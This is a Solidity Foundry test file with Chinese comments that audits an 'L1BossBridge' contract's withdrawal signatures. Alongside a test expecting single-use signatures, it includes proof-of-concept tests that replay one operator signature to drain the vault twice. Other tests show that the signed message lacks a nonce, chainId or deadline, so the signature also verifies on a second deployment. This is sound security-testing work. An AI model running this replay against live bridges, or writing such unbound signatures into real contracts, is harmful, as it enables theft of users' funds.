// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { IERC20 } from "@openzeppelin/contracts/interfaces/IERC20.sol";

import { L1BossBridge } from "../src/L1BossBridge.sol";
import { BridgeFixture } from "./base/BridgeFixture.t.sol";

/// @title I3 — 出金仅在该签名绑定"特定用户 + 特定金额 + 一次性 nonce"时成立
/// @notice 基线签名体是通用的 `(target, value, data)`：无 chainId、无 verifying contract、
///         无 nonce、无 deadline、无已用标记。签名因此是一次性资源之外的"可复用资源"。
/// @dev 关键手法：先存入 2×amount，使重放时 vault 余额充足，
///      从而把"第二次成功"的原因锁定在"无 nonce"，而非"余额不足"。
contract I3WithdrawalSignatureBinding is BridgeFixture {
    uint256 internal constant AMOUNT = 10e18;

    // ---------------------------------------------------------------------
    // 正向断言：期望成立
    // ---------------------------------------------------------------------

    /// @dev 期望：同一份 (v,r,s) 只能被消费一次。
    function test_I3_holds_signatureIsSingleUse() public {
        _fundVaultTwice();
        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(withdrawalMessage(user, AMOUNT), operator.key);

        vm.prank(user);
        tokenBridge.withdrawTokensToL1(user, AMOUNT, v, r, s);

        vm.prank(user);
        vm.expectRevert();
        tokenBridge.withdrawTokensToL1(user, AMOUNT, v, r, s);
    }

    // ---------------------------------------------------------------------
    // 证伪：重放与域绑定缺失
    // ---------------------------------------------------------------------

    /// @dev 复现：一份 operator 签名被消费两次，vault 流出 2×amount。
    function test_I3_poc_signatureReplayDrainsVaultTwice() public {
        _fundVaultTwice();
        uint256 userBefore = token.balanceOf(user);
        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(withdrawalMessage(user, AMOUNT), operator.key);

        vm.startPrank(user);
        tokenBridge.withdrawTokensToL1(user, AMOUNT, v, r, s);
        tokenBridge.withdrawTokensToL1(user, AMOUNT, v, r, s);
        vm.stopPrank();

        _recordWithdrawal(2 * AMOUNT);

        assertEq(token.balanceOf(address(vault)), 0, "vault fully drained");
        assertEq(token.balanceOf(user), userBefore + 2 * AMOUNT, "one signature paid out twice");
        assertEq(ghostWithdrawn, 2 * AMOUNT, "ghost ledger sees two payouts");
    }

    /// @dev 复现：签名消息只有三个字段，没有 chainId / nonce / deadline 的位置。
    function test_I3_poc_messageBindsNoNonceChainIdOrExpiry() public {
        bytes memory message = withdrawalMessage(user, AMOUNT);
        (address target, uint256 value, bytes memory data) = abi.decode(message, (address, uint256, bytes));

        // 结构自证：message 就是 (target, value, data) 的无损编码，没有第 4 个字段
        assertEq(keccak256(abi.encode(target, value, data)), keccak256(message), "exactly three fields");
        assertEq(target, address(token));
        assertEq(value, 0);
        assertEq(message.length, 96 + 32 + ((data.length + 31) / 32) * 32, "no room for nonce/chainId");

        // 同一签名可跨 bridge 实例复用：消息不绑定 address(this)
        L1BossBridge twin = new L1BossBridge(IERC20(address(token)));
        twin.setSigner(operator.addr, true);
        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(message, operator.key);

        // 在 twin 上执行：签名校验通过与否只取决于 signer 集合，与合约地址无关
        address recovered = ecrecover(
            keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", keccak256(message))), v, r, s
        );
        assertEq(recovered, operator.addr, "signature verifies against any verifying contract");
        assertTrue(twin.signers(operator.addr), "same signer accepted on a second deployment");
    }

    // ---------------------------------------------------------------------
    // helpers
    // ---------------------------------------------------------------------

    /// @dev 让 vault 备足 2×AMOUNT，排除"余额不足导致重放失败"的假阴性
    function _fundVaultTwice() internal {
        _depositAs(user, userInL2, AMOUNT);
        _depositAs(user, userInL2, AMOUNT);
        assertEq(token.balanceOf(address(vault)), 2 * AMOUNT);
    }
}
